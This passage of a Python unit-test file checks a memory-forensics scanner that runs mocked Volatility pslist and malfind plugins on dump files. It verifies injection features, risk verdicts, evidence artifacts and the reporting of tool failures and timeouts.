                    "volatility_path": r"C:\Custom\vol.exe",
                },
                job_id="machine-memory",
            )
        resolver.assert_called_once_with(r"C:\Custom\vol.exe")

        dump_resolved = dump.resolve()
        self.assertEqual(commands, [
            [vol_path, "-f", str(dump_resolved), "-r", "json", "windows.pslist"],
            [vol_path, "-f", str(dump_resolved), "-r", "json", "windows.malfind"],
        ])
        evidence_dir = Path(result["evidence_dir"])
        expected_features = {
            "pslist.nproc": 3.0,
            "pslist.nppid": 2.0,
            "pslist.avg_threads": 15.0,
            "pslist.avg_handlers": 230.0 / 3.0,
            "handles.nhandles": 230.0,
            "handles.avg_handles_per_proc": 230.0 / 3.0,
            "malfind.ninjections": 3.0,
            "malfind.commitCharge": 7168.0,
            "malfind.protection": 2.0,
            "malfind.uniqueInjections": 2.0,
        }
        memory = result["memory"]
        self.assertTrue(memory["available"])
        self.assertTrue(memory["requested"])
        self.assertIsNone(memory["reason"])
        self.assertEqual(memory["feature_schema"], MEMORY_PARTIAL_SCHEMA)
        self.assertEqual(set(memory["features"]), set(MEMORY_PARTIAL_FEATURES))
        for name, expected in expected_features.items():
            self.assertAlmostEqual(memory["features"][name], expected, places=6, msg=name)
        self.assertEqual(memory["processes_scanned"], 3)
        self.assertEqual(memory["malfind_regions"], 3)
        self.assertEqual(memory["injected_processes"], 2)
        self.assertEqual(memory["memory_dump_path"], str(dump_resolved))
        self.assertEqual(memory["volatility_plugins"], ["windows.pslist", "windows.malfind"])
        self.assertEqual(memory["feature_completeness"], 1.0)
        self.assertEqual(memory["thresholds"], THRESHOLD_RECORD)
        self.assertEqual(memory["model"]["version"], "memory-test-partial")
        self.assertEqual(memory["warnings"], [])
        self.assertTrue(memory["corroborated"])
        self.assertEqual(memory["corroboration_reasons"], ["malfind injections=3"])
        self.assertEqual(memory["verdict"], verdict_for(memory["risk_score"])[0])
        self.assertEqual(memory["threat_level"], verdict_for(memory["risk_score"])[1])
        self.assertEqual(memory["probability"], round(memory["probability"], 4))
        self.assertIn("Parsed 3 process(es) and 3 malfind region(s) (2 injected PID(s))", memory["summary"])
        self.assertIn(f"score {memory['risk_score']:.2f}", memory["summary"])
        flag_labels = {flag["label"]: flag for flag in memory["flags"]}
        self.assertIn("malfind injected regions", flag_labels)
        self.assertEqual(flag_labels["malfind injected regions"]["count"], 3)
        self.assertEqual(flag_labels["malfind injected regions"]["severity"], "strong")
        self.assertEqual(memory["evidence"]["malfind_injections"], 3.0)
        self.assertEqual(memory["evidence"]["feature_count"], 10)
        self.assertEqual(memory["evidence"]["clamped_features"], [])
        self.assertEqual(memory["evidence"]["model_features"], memory["features"])
        self.assertEqual(result["model_meta"], {"memory": "memory-test-partial"})

        pslist_disk = json.loads((evidence_dir / "memory_pslist.vol.json").read_text(encoding="utf-8"))
        self.assertEqual(pslist_disk, {"plugin": "windows.pslist", "rows": pslist})
        malfind_disk = json.loads((evidence_dir / "memory_malfind.vol.json").read_text(encoding="utf-8"))
        self.assertEqual(malfind_disk, {"plugin": "windows.malfind", "rows": malfind})
        features_disk = json.loads((evidence_dir / "memory_features.json").read_text(encoding="utf-8"))
        self.assertEqual(features_disk["schema"], MEMORY_PARTIAL_SCHEMA)
        self.assertEqual(features_disk["processes_scanned"], 3)
        self.assertEqual(features_disk["malfind_regions"], 3)
        for name in MEMORY_PARTIAL_FEATURES:
            self.assertAlmostEqual(features_disk["features"][name], expected_features[name], places=6)
        self.assertEqual([item["name"] for item in result["artifacts"]], [
            "memory_pslist.vol.json",
            "memory_malfind.vol.json",
            "memory_features.json",
            "scan_report.json",
        ])
        kinds = {item["name"]: (item["kind"], item["engine"]) for item in result["artifacts"]}
        self.assertEqual(kinds["memory_pslist.vol.json"], ("volatility", "memory"))
        self.assertEqual(kinds["memory_malfind.vol.json"], ("volatility", "memory"))
        self.assertEqual(kinds["memory_features.json"], ("features", "memory"))
        self.assert_all_artifacts_hashed(result)
        self.assert_report_consistent(result)
        self.assertEqual(result["unavailable_sources"], [])
        expected_combined = combine_engine_results({
            "memory": {
                "available": True,
                "verdict": memory["verdict"],
                "risk_score": memory["risk_score"],
                "corroborated": memory["corroborated"],
                "corroboration_reasons": memory["corroboration_reasons"],
            }
        })
        self.assertEqual(result["combined"]["verdict"], expected_combined["verdict"])
        self.assertEqual(result["combined"]["threat_level"], expected_combined["threat_level"])
        self.assertEqual(result["combined"]["risk_score"], expected_combined["risk_score"])
        self.assertIn("memory", result["summary"])
        self.assertTrue(all(event["job_id"] == "machine-memory" for event in emitter.events))

    def test_volatility_failures_are_reported_without_memory_artifacts(self):
        dump = self.workspace / "dumps" / "failure.raw"
        dump.parent.mkdir(parents=True, exist_ok=True)
        dump.write_bytes(b"BROKEN")

        def run_case(first_stdout: bytes, first_code: int, first_stderr: bytes, second_stdout: bytes = b"", second_code: int = 0, second_stderr: bytes = b""):
            responses = [
                SimpleNamespace(returncode=first_code, stdout=first_stdout, stderr=first_stderr),
                SimpleNamespace(returncode=second_code, stdout=second_stdout, stderr=second_stderr),
            ]
            calls = 0

            def fake_run(command, **kwargs):
                nonlocal calls
                response = responses[calls]
                calls += 1
                return response

            with mock.patch.object(machine_scan, "_volatility_binary", return_value=("vol.exe", [])), mock.patch.object(
                machine_scan.subprocess, "run", side_effect=fake_run
            ), mock.patch.object(machine_scan.shutil, "which", return_value=None):
                return self.run_scan({"memory_dump_path": str(dump)})

        scenarios = [
            ("pslist exits nonzero", b"", 1, b"Invalid memory image", b"", 0, b"", "pslist failed"),
            ("pslist empty", b"[]", 0, b"", b"", 0, b"", "returned no processes"),
            ("malfind fails", b'[{"PID": 4}]', 0, b"", b"", 2, b"malfind crashed", "malfind failed"),
        ]
        for label, first_out, first_code, first_err, second_out, second_code, second_err, expected in scenarios:
            with self.subTest(label=label):
                result, _emitter, _ctx = run_case(
                    first_out, first_code, first_err, second_out, second_code, second_err
                )
                memory = result["memory"]
                self.assertFalse(memory["available"])
                self.assertTrue(memory["requested"])
                self.assertIn("Volatility windows.", memory["reason"])
                self.assertIn(expected, memory["reason"])
                if expected == "pslist failed":
                    self.assertIn("Invalid memory image", memory["reason"])
                if expected == "malfind failed":
                    self.assertIn("malfind crashed", memory["reason"])
                self.assertEqual(result["unavailable_sources"][0]["source"], "memory")
                evidence_dir = Path(result["evidence_dir"])
                self.assertEqual(sorted(path.name for path in evidence_dir.iterdir()), ["scan_report.json"])
                self.assertEqual([item["name"] for item in result["artifacts"]], ["scan_report.json"])
                self.assertIsNone(result["combined"]["verdict"])
                self.assert_report_consistent(result)

    def test_memory_python_script_error_and_configurable_timeout_are_reported(self):
        dump = self.workspace / "dumps" / "timeout.raw"
        dump.parent.mkdir(parents=True, exist_ok=True)
        dump.write_bytes(b"RAW-MEMORY-IMAGE")
        with mock.patch.object(
            machine_scan,
            "_volatility_binary",
            side_effect=RuntimeError("Volatility 3 script 'vol.py' requires a real Python interpreter"),
        ):
            result, _emitter, _ctx = self.run_scan({"memory_dump_path": str(dump)})
        memory = result["memory"]
        self.assertFalse(memory["available"])
        self.assertIn("requires a real Python interpreter", memory["reason"])

        calls: list[dict] = []

        def timeout_run(command, **kwargs):
            calls.append(dict(kwargs))
            raise machine_scan.subprocess.TimeoutExpired(command, kwargs.get("timeout"))

        with mock.patch.object(
            machine_scan, "_volatility_binary", return_value=("vol.exe", [])
        ), mock.patch.object(machine_scan.subprocess, "run", side_effect=timeout_run):
            result, _emitter, _ctx = self.run_scan(
                {"memory_dump_path": str(dump), "memory_timeout_seconds": 900}
            )
        self.assertEqual(calls[0]["timeout"], 900)
        memory = result["memory"]
        self.assertFalse(memory["available"])
        self.assertIn("timed out after 900 seconds", memory["reason"])
        self.assertEqual(result["unavailable_sources"][0]["source"], "memory")

    def test_memory_without_matching_active_model_is_unscored_but_recorded(self):
        dump = self.workspace / "dumps" / "nomodel.raw"
        dump.parent.mkdir(parents=True, exist_ok=True)
        dump.write_bytes(b"RAW")
        pslist = [{"PID": 4, "PPID": 0, "Threads": 2, "Handles": 3}]
        empty_db = create_db(self.workspace / "empty-registry.db")

        def fake_run(command, **kwargs):
            plugin = command[-1]
            stdout = json.dumps(pslist).encode() if plugin == "windows.pslist" else b"[]"
            return SimpleNamespace(returncode=0, stdout=stdout, stderr=b"")

        with mock.patch.object(machine_scan, "_volatility_binary", return_value=("vol.exe", [])), mock.patch.object(
            machine_scan.subprocess, "run", side_effect=fake_run
        ):
            result, _emitter, _ctx = self.run_scan(
                {"memory_dump_path": str(dump)}, db_path=empty_db
            )
        memory = result["memory"]
        self.assertTrue(memory["available"])
        self.assertIsNone(memory["verdict"])
        self.assertIsNone(memory["risk_score"])
        self.assertEqual(memory["processes_scanned"], 1)
        self.assertEqual(memory["malfind_regions"], 0)
        self.assertEqual(memory["injected_processes"], 0)
        self.assertTrue(
            any("No active Memory model matches" in warning for warning in memory["warnings"])
        )
        self.assertIn("the capture was not scored", memory["summary"])
        self.assertEqual(memory["flags"], [])
        self.assertEqual(result["model_meta"], {})
        self.assertEqual([item["name"] for item in result["artifacts"]], [
            "memory_pslist.vol.json",
            "memory_malfind.vol.json",
            "memory_features.json",
            "scan_report.json",
        ])
        self.assert_report_consistent(result)


if __name__ == "__main__":
    unittest.main()
